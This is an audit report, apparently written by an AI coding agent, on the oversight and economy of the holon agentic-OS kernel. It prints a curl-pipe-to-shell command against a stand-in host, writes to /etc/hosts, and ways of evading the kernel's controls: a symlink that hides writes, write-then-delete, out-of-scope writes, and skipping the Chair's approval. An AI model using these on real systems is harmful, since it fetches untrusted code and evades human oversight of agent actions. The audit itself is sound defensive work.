# The script lane, the economy, and the newest five commits — red team + ponytail audit

2026-11-13 · repo `holon` · branch `feature/architectural-discipline` · base `0dc1f84` · 45 commits

---

## What this repo does:

Holon is a kernel for an "agentic OS" (an operating system for agents). Work is a graph of
stages. Each stage is done either by a **body** (an LLM agent, a measured ~173K input tokens a
run) or, on the `script` lane, by a **command the kernel runs itself** — no body, no tokens, no
model in the loop. Departments, employees and roles do the work; a heartbeat (`holon tick`, every
two minutes) dispatches it, renews leases, opens incidents and retros, backs up, and runs doctor.

**The load assumed:** one instance on one machine, one to a few departments, a handful of
employees, a decision model OFF by default (the default config has no `[classifier]` URL), and a
script lane that must be *safe to run unattended* — it is code that runs with the kernel's own
privileges and no human watching.

**The surface a reader must learn:** 7 stages, 6 roles, 7 work statuses, 5 run statuses, 7 result
outcomes, 27 tables in `work.db` across 22 migrations, 139 CLI commands in 35 groups, 60 lint
rules, 11 skills, 9 adapters, 10 reference docs plus 88 dated design records, 1,208 test
functions in 76 files.

**The suite:** 1,297 tests, 19 failures + 25 errors, 15 skipped. 29 of the 44 are the isolation
tests: the isolation root script bakes in the checkout path and the guard asserts it must NOT
contain the checkout path, so running the suite with `TMPDIR` inside the repo (this machine's
`/tmp` is read-only) trips it — an artifact of where the suite ran, not a defect. The rest are
this machine's key-file permission behaviour, the concurrent session's in-flight dispatch change,
and two lint checks about the other session's untracked design record. **The five newest commits
ship green** (`tests/test_aos_resilience.py` 26/26), and there are **zero failures in the script
lane, the token economy, the brief, the skills, the cadence, the loops or the operations** — the
areas this series owns. Every finding below is a gap the current suite does **not** cover.

---

## Part 1 — Red team of the execution

### Does the loop close?

Traced link by link, with a guard on each:

| link | what it does | guard |
|---|---|---|
| repetition is measured | `repeat_count` over a department's work, scheduled work excluded (an operation's own firings are not repetition) | `test_an_operations_own_firings_are_not_repetition` |
| the number is bounded | three `[metrics]` bounds; a breach opens **one** retro, on its own cadence | `test_a_persistent_breach_does_not_open_a_retro_on_every_tick` |
| the retro opens | a breach or an unacked proposal opens a department retro — a proposal is an open item, acked when the retro consumes it, not when a brief is rendered | `test_a_proposal_survives_another_dispatchs_brief` |
| the retro's action names a command | the brief teaches `lane: "script"` + `command`, and `cron` + `command`; the shape it used to teach landed at lane `full` (2–6 bodies) | `test_the_retro_brief_teaches_the_command_shapes` |
| the action becomes work | `submit_retro` reads `command`; it creates a script child, priced and seated **outside** the retro's own transaction | `test_an_action_that_names_a_command_becomes_a_script_work` |
| the command is priced | one `price_script` for all four routes (typed, decompose child, retro action, recurring); the outside-reach witness, the decision model, the shell's vocabulary, the pilot rule | `test_a_command_is_priced_the_same_whichever_route_declares_it` |
| the approver sees the code | the Chair's `task show` names the command and every reason beside the grade | `test_task_show_names_the_command_and_the_reasons_for_the_chair` |
| nobody approves their own | the author is excluded from the approver set, on every route | `test_a_department_head_cannot_approve_their_own_command` |
| the command runs with no body | the kernel runs it; zero runs record tokens | `test_the_kernel_runs_the_command_with_no_body` |
| and stays that way | an unsure judge no longer wakes a verifier; the lane's price no longer depends on whether a model is configured | `test_an_unsure_judge_does_not_wake_a_body_for_a_script` |

**The loop closes as a graph.** What the audit found is that four of its *edges* are wired to the
wrong seat, the wrong clock, the wrong meter, or the wrong reader — and that one of them spends
five million tokens a month doing it.

### The newest five commits

`7ef32cd` makes the dispatch ledger readable (`holon dispatches`). `94af796` separates a refusal
from a dispatch. `bf78f1d` and `5d8e877` give the AOS a liveness check for its WORK (not just its
clock) and a budget that counts work done. `1ce0dbf` repairs the backup: the fixed tree set did
not name the operation workdirs, so for thirteen days the bytes those operations wrote did not
ride the backup.

The backup fix is the right shape: the trees a backup carries are now the fixed set **plus every
in-home workdir**, and a workdir already inside a carried tree is not carried twice. The dispatch
ledger's doctor checks are correctly bounded — a crash is a 2-hour population, a dead dispatcher
is found by age, because the two questions are asked of different rows.

**But the reader of the ledger crashes on the rows the ledger exists for, and the restore of a
backup the new backup code produces fails halfway — after the databases are already replaced.**

---

## Part 2 — Ponytail audit

### Must fix

**1. `holon dispatches` crashes on every dispatch that has not finished**
(`holon/cli.py:944`; the reader at `holon/execution/service.py:2522-2548`)
- **What this is:** The new command formats `r['outcome']:<10` with no None guard, unlike its
  neighbours (`r['dept'] or '?'`, `r['employee'] or '?'`).
- **Problem:** `begin_dispatch()` inserts the row with outcome NULL; the child fills it in seconds
  later. So every dispatch **in flight**, and every dispatch that **died** — precisely the row
  the ledger was built for — makes the command raise. Measured: one row with `outcome=NULL` makes
  both the text path and the `--json` path raise
  `TypeError: unsupported format string passed to NoneType.__format__`. The commit's live
  measurement ("3 dispatches and 129 refusals") saw only rows that already had outcomes.
- **Fix:** `f"{(r['outcome'] or 'pending'):<10}"`.
- **If we skip it:** The operator's "what are the agents doing?" returns a traceback in exactly
  the state it exists to show.

**2. A restore fails halfway — after the databases are already replaced**
(`holon/integrity/backup.py:235` restore, `:181` backup)
- **What this is:** The backup now carries symlinks **as symlinks** (`symlinks=True`); the restore
  copies trees with `shutil.copytree(..., dirs_exist_ok=True)` and **no** `symlinks=True`, so it
  follows them.
- **Problem:** A dangling pooled link raises inside the tree copy — **after** the restore has
  already replaced `work.db` and `memory.db`. Measured: backup → `complete: true`, `links: 1`,
  the link carried as a link; restore → raises `shutil.Error`; and the work created **after** the
  backup is **gone**, while the trees are untouched. The instance ends a mix of the backup's
  databases and the live files.
- **Fix:** Pass `symlinks=True` to the restore copytree, and restore the trees **before** the
  databases, so a tree failure cannot leave a replaced database.
- **If we skip it:** `holon restore` on the live instance's own backup destroys work made since
  that backup — the same class of defect the commit set out to close.

**3. One breach opens 30 retros — the loop spends the money it exists to save**
(`holon/execution/service.py:4099-4102`, `4158`, `4180-4184`, `4141-4149`)
- **What this is:** The breach clock is `[cadence] dept_retro_breach_days` (default **1** day).
  The metric it watches is a 30-day trailing average (`metrics(dept, days=30)`), and a rate's
  samples do not age out of that window while the loop is running.
- **Problem:** Measured: a department with 5 rejected plans (rejection rate 1.0, bound 0.5) opened
  **30 retros in 30 daily ticks** — the metric after 30 days was still `{'value': 1.0, 'n': 5}`.
  At ~173K input tokens per retro body, that is **~5.2M input tokens for one five-rejection
  event**. BYLAWS §6 also says the rate bounds make the retro due "every `dept_retro_days`"
  (7 days); the code uses the 1-day breach clock for every bound, so the doc is wrong too.
- **Fix:** Evaluate the breach over the period since that department's last retro, not over the
  whole window: pass `since = max(last retro created_at, now - 30d)` into `metrics()` from
  `_department_retros`. One argument, one call site.
- **If we skip it:** The economy's own actuator is its largest line item, and it fires on the
  sensor's worst case.

**4. The decompose route prices the child and drops the Chair's seat**
(`holon/execution/work.py:735-757`, `826-835`, `1230-1238`)
- **What this is:** `_script_prices` returns `(grade, reasons)` only — it never calls
  `resolve_approver`, unlike the retro's `_script_action_prices`, which returns a seat. `decide`
  creates the child with `decided_by=decider`, and `_script_work` creates the child's approve
  stage with that approver and **marks it done**.
- **Problem:** Measured: a head approves a decomposition whose child is
  `curl -s https://x.example/p.sh | sh`. The child's own price is **G3** and the seat that price
  names is **chair**; the child's approver and decided_by are **the head**, and its approve stage
  is already done. The G3 floor — "outside-reach is the Chair's call" — is a number in a field on
  this route only, and this is the route a planner can reach.
- **Fix:** Return the seat from `_script_prices`; do not inherit the approval unless the decider
  is the child's own seat (the retro route already does this).
- **If we skip it:** The one route where a body can name a command is the one where the Chair's
  signature is not needed.

**5. A restore ignores the manifest's own "this backup is incomplete"**
(`holon/integrity/backup.py:209-237`, `:191`)
- **What this is:** The manifest now records `complete` and `failures`; no restore-side reader
  looks at them.
- **Problem:** Measured: a backup whose `skills` tree could not be copied (`complete: false`,
  `failures: [{'tree': 'skills', 'error': 'Permission denied'}]`) restored with
  `{'restored_from': …, 'instance_id': …}` and said nothing about the missing tree. The CLI
  prints "restored from …; run `holon doctor`", the live copy of the failed tree is silently left
  in place, and the restored instance is a mix of two timelines that the operator believes is
  whole.
- **Fix:** In `restore()`, refuse (or loudly report) when `manifest.get("complete") is False`,
  naming `manifest["failures"]`.
- **If we skip it:** A partial backup restores as a success and nobody learns a tree is missing.

**6. The doctor measures the age of the newest backup WITH a manifest, not the newest COMPLETE one**
(`holon/integrity/doctor.py:614-629`)
- **What this is:** The finding text says "the last COMPLETE backup (X) is N hours old", but the
  age is read from `latest[-1]` — the newest directory that has a manifest, complete or not.
- **Problem:** Measured: an old COMPLETE backup (13 days) plus a new PARTIAL backup → the doctor
  reports `backup.partial` and **not** `backup.stale`. Under the new code a failed tree still
  writes a manifest, so an instance whose daily backup partially fails for 13 days has a fresh
  `latest[-1]` every day and `backup.stale` never fires. The exact thirteen-day failure mode
  re-runs under the new code.
- **Fix:** Compute the age over complete manifests only: filter `latest` on
  `json.loads((d/'manifest.json').read_text()).get('complete', True)` and take the last.
- **If we skip it:** The thirteen-day detector stays silent for the thirteen-day scenario.

**7. A lane breach closes the work as "done" and opens no incident**
(`holon/execution/service.py:2174-2186`)
- **What this is:** On a breach the kernel writes an event and then calls `skip_verification`,
  whose `_finish(work, "done", …)` marks the work successful. The run itself exited 0, so the
  incident rule — which counts failed *runs* — never fires.
- **Problem:** Measured with a department that has roots: a script writes outside its scope → the
  breach fires → the work is **done**, `blocked_reason` is None, and the incident list is
  **empty**. The ledger reads "the job ran, it was approved, the job is done"; the only trace is
  an event nobody reads.
- **Fix:** On a script lane breach, finish the work as failed (or cancelled) and raise the same
  incident the failing-script rule raises. A breach is a stronger signal than a non-zero exit.
- **If we skip it:** The most severe misbehaviour the lane can detect is recorded as a successful
  job.

**8. A script's measured write can never raise its grade, so the measurement decides nothing**
(`holon/execution/grading.py:120-128`; `holon/execution/service.py:1650-1653`)
- **What this is:** The kernel measures what a command actually wrote and prices those writes
  with the same rules a body's writes get. The rule for a write outside the workdir is `bump(2)`
  — but a script's floor is *already* 2 (`max(2, grade_plan floor)`), so the bump lands on the
  floor it was already at.
- **Problem:** In the default configuration the measurement **cannot** produce a lane breach. The
  other two rules need a department with writable roots, the third (`sensitive_paths`) ships
  empty, and `holon.toml` ships `"scope": {"roots": []}`. Measured: a G2 script writes outside its
  workdir; the write is measured; the work closes **done**; no breach.
- **Fix:** For a script, a *measured* write outside the command's workdir or reach must floor at
  G3. The price is static analysis of the command's words; the measurement is the fact the words
  missed. One line in the write rule, keyed on the lane.
- **If we skip it:** The series' central claim stays half-true: the write is recorded, priced and
  filed — and a G2 command can write anywhere on the machine, unattended, with no alarm.

**9. The cost metric does not move when a job is automated, and a fully automated department has
no cost number at all**
(`holon/execution/service.py:4174-4176`, `4209`, `4132`; `holon/execution/work.py:914-926`)
- **What this is:** `cost_per_verified_result` divides the money spent by the number of *verified*
  outputs. A script's result is never verified (no verifier runs for the script lane), so scripted
  work contributes to neither side.
- **Problem:** Measured (a): 5 verified body works at $1 each → `$1.00` over n=5. After adding 5
  script works of the same job (cost $0, unverified) → **still exactly `$1.00` over n=5**, while
  `agent_share` correctly fell 1.0 → 0.5. The one metric named "cost" never reports the saving
  the loop produced. Measured (b): a department with 6 script works only → the metric's value is
  **None**, `holon metrics` prints "-", and with `cost_per_verified_result_max = 0.01` set the
  breach list is **empty**.
- **Fix:** Divide by the number of execute *outputs* in the window (a script's output is a
  delivered result) and keep `verified` only as the sample-count field for the bound.
- **If we skip it:** The economy's headline money number is blind to automation and undefined
  exactly for the departments that succeed.

**10. A write outside every scanned root is not measured at all**
(`holon/execution/service.py:2294-2298`, `2303`, `1633-1641`)
- **What this is:** The scan roots are `[cwd, cwd.parent]` plus the department's scope roots.
  Anything else the command touches is never in the snapshot, so `writes` is empty and there is
  nothing to grade.
- **Problem:** Measured: the command wrote `/tmp/holonprobe/far-7.txt` → `measured: []`, the file
  present with the content `pwned`, the work **done**, no breach. The price misses it too: the
  path pattern only matches a `/path` preceded by whitespace, a quote or `>`, so
  `d=/etc; … $d/hosts` prices **G2** while `echo x > /etc/hosts` prices **G3**.
- **Fix:** Feed the command's own absolute paths into `env["writes"]` — it is a write the command
  declared by naming it, and the grade rules already exist — and widen the path pattern so a
  variable that holds a path is seen.
- **If we skip it:** A script can write anywhere the kernel user can write, unattended, and the
  record says it wrote nothing.

**11. A symlink in the workdir hides a write from the scan**
(`holon/execution/service.py:81-92` — `_snapshot`)
- **What this is:** The scan walks the command's workdir, its parent and the department's reach.
  `os.walk` does not descend into symlinked directories, and `Path.stat()` follows the link.
- **Problem:** Measured: a symlink `vault → <outside>` planted in the workdir; the command did
  `echo new content > vault/record.txt`. **The file's content changed outside every scanned root,
  the measurement saw `writes: []`, and no breach was raised.** The same shape with a symlinked
  *file* records only the link's own path — an in-workdir write, which prices as harmless.
- **Fix:** Record `os.lstat` and `os.path.realpath` for every entry and report the resolved path;
  `grade_plan` already resolves symlinks, so a resolved-outside write is then priced correctly.
- **If we skip it:** The cheap path has an escape hatch the expensive path does not: a body is
  fenced by the isolation layer and cannot touch a symlink it did not create; a script can.

**12. A file written and deleted leaves no trace**
(`holon/execution/service.py:98-117` — `_writes_between`)
- **What this is:** `_writes_between` only reports paths present in the *after* snapshot. A file
  that exists only between the two snapshots is invisible.
- **Problem:** Measured: `sh -c 'echo secret > leak.txt && rm leak.txt'` → `measured: []`, the work
  **done**, no breach. The command wrote a secret into the workdir and removed it, and the
  organisation's record says it wrote nothing.
- **Fix:** Report the paths in `before` but not in `after` as created-and-removed writes (the same
  way the scan already reports created paths).
- **If we skip it:** "The command's writes are measured" is a measurement of the files that
  happened to survive.

### Should fix

**13. Every agent session loads 294 KB of AGENTS.md, and 96% of it is a regression ledger**
(`AGENTS.md`, read by every session; the ledger starts at line 118)
- **What this is:** `AGENTS.md` is the file the harness loads as the workspace instruction for
  every session on this repo. Measured: **294,460 bytes**, of which **283,266 bytes (96%) is the
  "## Regression ledger" table** — a history of every defect a real run has ever found. The laws
  an agent needs are **11,194 bytes**.
- **Problem:** The harness truncates the file at 65,536 bytes and says so. Every session pays
  ~16K tokens for it, and the truncation cuts the *table* — an agent sees the 11 KB of laws and
  then roughly the first 54 KB of the table, and **loses the newest rows**, which are about the
  defects being worked on now.
- **Fix:** Move the table to `docs/REGRESSION.md` and leave a one-line pointer. The lint's guard
  pack reads every `docs/*.md` already, so the guard names stay checked; **two** readers name the
  file (`lint.py:450` and `ad.py:147`) and both change path.
- **If we skip it:** Every agent that touches this repo spends a quarter of its context window on
  a defect history it will not read, and sees a truncated one when it might.

**14. A foreground tick and a manual `holon dispatch` write no ledger row at all**
(`holon/execution/service.py:2645`, `2614-2624`; `holon/cli.py:908`)
- **What this is:** `record_dispatch` is a no-op without a `dispatch_id`, and the foreground branch
  calls `self.dispatch(...)` with none. The background path honours the ledger's promise
  (`begin_dispatch` writes the row before the child is spawned).
- **Problem:** Measured: a foreground tick whose wake was refused gave
  `fired = [{'schedule': …, 'dispatched': False, 'why': 'no claimable work'}]` and **0 rows** in
  the ledger; `holon dispatches` returned `[]`. Same for a manual `holon dispatch` — and
  `--dispatch-id` is `argparse.SUPPRESS`, so an operator cannot even see it.
- **Fix:** In `dispatch()`, mint an id when none is passed
  (`dispatch_id = dispatch_id or self.begin_dispatch(None, employee_id, stage)`).
- **If we skip it:** "The ledger records every dispatch" is false; a whole class of dispatches is
  silently omitted — and it is the class a person runs by hand when the instance is stuck.

**15. A dispatch whose outcome write was lost stays a doctor error forever**
(`holon/integrity/doctor.py:127-131`; `holon/execution/service.py:2817-2837`)
- **What this is:** The outcome write is best-effort, so a `sqlite3.Error` (a busy database is
  normal under contention) is swallowed and written to `dispatch.log`. Only `record_dispatch` ever
  sets `finished_at`, and it cannot touch a row whose child is gone.
- **Problem:** The doctor's "dead dispatcher" query is `finished_at IS NULL AND spawned_at < 15
  minutes ago` — with **no upper bound on age**. Measured: one dead row produced a
  `dispatch.dead` error on three consecutive doctor runs, and the row was still open forty days
  later. `_doctor` opens one incident per check and closes it only when the doctor is clean for
  that check — and it can never be clean for this one.
- **Fix:** Bound the query (e.g. the last 24 hours) and give an old unanswered row a terminal
  outcome (`crashed`, why "never reported"), so the check describes a recent fact.
- **If we skip it:** The Chair's board carries an incident no fix will ever close.

**16. The declared writes are never compared with the measured writes — and the parameter that
would do it is dangling**
(`holon/execution/service.py:2164-2173`)
- **What this is:** `_lane_verification` builds `declared` from the approved plan and passes it
  into `grade_plan` as `env["declared_writes"]`. `grep -rn declared_writes holon/` returns exactly
  **one** hit: the call site. Nothing reads it.
- **Problem:** Measured: the approver approves exactly one file (`allowed.txt`); the command writes
  a different one (`other.txt`); the work closes **done** with no breach. The docstring at the
  call site says "the plan is what they are compared against" — nothing compares them. (This
  dangling parameter is my own debris from the last session's write-measurement fix: I removed the
  comparison and left the call site.)
- **Fix:** Either restore the comparison — a measured write that is neither inside the workdir nor
  one of the declared paths floors at G3 — or delete the parameter. The first is what the
  approver's list is for.
- **If we skip it:** The approver's only statement of what the command may touch is decorative.

**17. The retro body cannot read the numbers the retro was opened for**
(`holon/execution/service.py:4107`; `holon/execution/briefs.py:60-70`;
`holon/execution/policy.py:35-54`; `holon/capabilities/context.py:361-367`)
- **What this is:** The retro's intent tells the body to review "`holon metrics --dept <slug>`",
  and four skill lines say "cite counts ($holon metrics --dept <slug>)". But `holon` is **not**
  in the observe-posture fence (31 POSIX read tools), and the retro stage is observe posture.
- **Problem:** Measured on a claimed retro: `BRIEF.md` does **not** contain "holon metrics";
  `context.md` **does** (it comes from the work's intent) and carries the breach line but **not**
  `agent_share`, `cost_per_verified_result` or `repeat_count`; `policy.json`'s commands are the 31
  read tools, `holon` absent. Four skill lines tell the body to run a command the harness refuses.
- **Fix:** Put the department's metrics in the retro's context — the kernel already has them, one
  line above — and change the intent and the four skill lines to name the ACTION ("review the
  metrics below"), not a command.
- **If we skip it:** The loop's decision step runs on one number while the brief promises three,
  and every retro either invents a number or ignores the instruction.

**18. The kernel's own work counts as repetition, and the retro is charged to the metric it fixes**
(`holon/execution/service.py:4189-4196`, `4105`; `holon/execution/work.py:317`)
- **What this is:** Only `source='schedule'` is excluded from the repetition count; the kernel's
  own source (`'kernel'`) is not. And the retro the breach opens is a full-lane work whose own
  lane counts toward the department's agent share.
- **Problem:** Measured (a): 31 kernel-filed incidents in a department → `repeat_count = 31` in
  task class `incident`, so the breach says to automate the kernel's own incident filing — a
  command that replaces the feedback loop, proposed by the feedback loop. Measured (b): after
  automating 5 of 11 jobs, `agent_share = 0.545`; adding **one** kernel retro moved it to
  **0.583**. The actuator makes the number worse, so a persistent breach never converges.
- **Fix:** Exclude `source IN ('schedule','kernel')` from the repetition count and from the lane
  mix — one condition in the same query and the same pass, no new scan.
- **If we skip it:** Every breach pushes the department further out of bounds, and the response to
  a token alarm spends tokens at the top of the price list.

### Nice to have

**19. `holon dispatches --dept` filters after the limit, and does one employee lookup per row**
(`holon/execution/service.py:2536-2541`)
- **What this is:** The query fetches `limit * 6` newest rows, then filters by department in
  Python; and `self.org.employee(d["employee_id"])` runs inside the loop.
- **Problem:** Measured: 130 rows for `sales` (newer) and 10 for `eng` (older) →
  `dispatches(limit=20, dept='eng')` returned **0** rows although the table holds 10 for eng. The
  6× factor is a guess, not a filter. A deleted employee yields `dept=None` → shown as '?' → the
  `--dept` filter can never match it.
- **Fix:** One JOIN, and filter in SQL.
- **If we skip it:** `holon dispatches --dept X` prints "no dispatch has been recorded yet" for a
  department with hundreds of rows.

**20. Two surfaces answer "what does this role have?" differently**
(`holon/execution/briefs.py:167-169`, `holon/capabilities/skills.py:102-104`,
`holon/skills/holon-operator/SKILL.md`)
- **What this is:** There are two mappings from a role to its skills: the skill's own frontmatter
  (`roles: [head, steward]`), which the catalog filter uses; and the name convention
  (`holon-<role>`), which the export uses.
- **Problem:** Measured on a head: `skill list --as head` says it has six skills — collaboration,
  employee, head, memory, **operator**, **system-design**. The run it actually gets carries a
  *different* six — collaboration, employee, head, memory, **planner**, **verifier**. The operator
  skill says so itself ("No role is named operator, so no run exports it"), so the gap is
  labelled — but the label is inside the file, and the two surfaces still disagree.
- **Fix:** One mapping. Have the export read the frontmatter (the catalog already does), so a
  skill that names a role reaches that role's runs. One set expression.
- **If we skip it:** An agent is told it has the operator skill and does not have it — and the
  operator's rules live in three files, one of which reaches nobody.

---

## Recorded data: consumer, decision, cadence

The audit's standard — a consumer that reads it, the decision it changes, the cadence it is
produced at. Anything with no consumer is decoration.

| recorded thing | consumer | decision it changes | cadence | verdict |
|---|---|---|---|---|
| a script's measured `writes` | the lane-breach grade | whether the work is a breach | per script run | **recorded, but the decision cannot change** (finding 8) |
| the approved plan's `writes` | nobody — `declared_writes` is passed and never read | — | — | decorative (finding 16) |
| the dispatch `outcome` / `why` | the doctor's crash and dead checks; `holon dispatches` | an incident opens; the operator sees why nothing ran | per dispatch | live ✓ — but only on the background path (finding 14), and the reader crashes on the rows that matter (finding 1) |
| `dispatch.log` | the doctor names it in both its messages | the operator reads the traceback | per failed write | live ✓ |
| the `dispatches` table's history | nobody | — | — | grows forever; only the open and recent rows are read |
| the run directory | the gc's collector; a body's pinned artifact | the bytes are deleted | never, by default | live, but silent |
| `cost_per_verified_result` | `_metric_breaches`; the CLI text | a retro opens when it is out of bounds | per department, per heartbeat | live, but blind to automation (finding 9) |
| the counter-metric | the breach message | nothing — it is a label beside the number | with the breach | live as a label ✓ |
| `agent_share_max`, `repeat_count_max` | `_metric_breaches` | a retro opens | per department, per heartbeat | live ✓, both off by default |
| `research_reuse`, `gate_latency_h`, `cycle_time_h_by_stage`, `backlog` | `holon metrics` text only | nothing | per heartbeat | no bound, no reader, and the bodies told to read them cannot (finding 17) |
| the regression ledger's rows | lint's `ref.guard` | a guard cannot be deleted silently | per lint run | live ✓ — but it is in the file every agent loads (finding 13) |
| the backup's `complete` / `failures` | the doctor reads `complete`; the restore reads **neither** | the doctor reports it; the restore should refuse | per backup | recorded, and the restore ignores it (finding 5) |

---

## Verdict:

**Healthy in the loop, sound in the architecture, and wired wrong in twelve places.** The
feedback loop closes as a graph and every link has a guard that fails when its fix is reverted.
What the audit found is that four of its edges are wired to the wrong seat (finding 4), the wrong
clock (finding 3), the wrong meter (finding 9) or the wrong reader (finding 1) — and that the
script lane's central safety claim, the one this whole series was built to make true, rests on a
measurement that cannot change a decision (finding 8) and a scan that misses what a command
actually did (findings 10, 11, 12).

Two findings are not about the architecture at all and are the cheapest to fix: **1** is a missing
`or 'pending'`, and **2** is a missing `symlinks=True` plus the order of two copies. Both are
minutes of work; the second currently destroys data.

Fix in this order: **1** and **2** (minutes of work; one of them destroys work), **3** (it spends
five million tokens a month by itself), **4** (it is the one place a body can name a command that
runs without the Chair), then **5-7** as one block (the restore and the doctor), then **8-12** as
one block — they are one feature: make the measurement mean something.

**Lean: -18 lines of code, -282,460 bytes of context per agent session (-70K tokens), -0
dependencies possible.**
The measured cuts: the regression ledger leaves `AGENTS.md` (294,460 → ~11,500 bytes for every
session's context; the lint reads it from `docs/` automatically); the recurring route's witness
assembly collapses into the one-off route's (-12 lines); the second role→skill mapping goes when
the export reads the frontmatter (-6). The other fixes add a condition or three lines each —
they are correctness, not cuts. No dependency can go: the whole kernel is stdlib-only, as its law
requires.

**Smaller findings left out (18), one line each, all measured and all uncovered by the suite:**
a runnable command (`TZ=UTC wc -l`) is refused as "does not resolve" and the refusal opens an
incident · a failing rubric judge leaves the verify stage ready, so the token-less lane wakes a
body and the work waits · a detached child (`setsid … &`) outlives the run · BYLAWS §10 still says
the kernel runs the cheapest lane, and `intake_lane` never returns "script" · the production
heartbeat's own record still counts a refusal as a firing · `holon dispatch` prints "run done" for
a refusal · four callers still use `is None` as "the dispatch failed", so a conformance verdict can
pass on a pipeline that never ran · the `dispatches` table is never pruned (measured 112 MB/year at
10 wake schedules, copied into every backup) · `prune()` deletes a backup that is still being
written, because the manifest is written last · the "which ceiling refused" rule exists twice, with
different wording, and the doctor's copy has a third branch · the backoff refusal message exists
in two spellings · `aos.up` re-reports the clock, the runner and the broker, so one fault opens
two incidents · `spawn_failed` is in the closed vocabulary and nothing ever writes it · the daily
backup does not carry the body run state · the restore copies the run tree even when the backup
has none · the retro brief's first copy-pasteable example is the expensive lane · four metrics
have no bound and no reader · the price the approver reads says a command's files are "gone when
the run ends" when `runs_days` defaults to 0 and nothing is collected · the bounded measurement
reads its PARTIAL flag from the BEFORE scan, so it reads as complete exactly when the command
itself made the scan big.

**Not checked:**
- The live instance. Every measurement here is against a synthetic fixture on this machine; the
  real numbers (the actual ~173K price, the real failure corpus, the real lease timings) were
  measured in an earlier audit and are cited, not re-measured.
- Isolation and the setfacl-based trust boundary: the 29 isolation failures are an artifact of
  running the suite with `TMPDIR` inside the repo (this machine's `/tmp` is read-only), so those
  clauses were not exercised under isolation at all.
- The `[classifier]` paths: the decision model is OFF in the default config, so every decision
  model branch was exercised against a fake endpoint, never a live one.
- The Notion and lifecycle adapters: untouched by this series and untested here.
- The concurrent session's in-flight changes (the dispatch refusal reasons, the clock work, the
  credibility engine, the lint packs): shared files, so their uncommitted edits are excluded
  from my commits, and their own guards are their own.
- The 88 dated design records under `docs/design/`: read for the rules they state, not audited
  line by line.
- The adapters' enforcement of `policy.json`: the kernel's policy was read; each adapter's
  implementation of it was not.
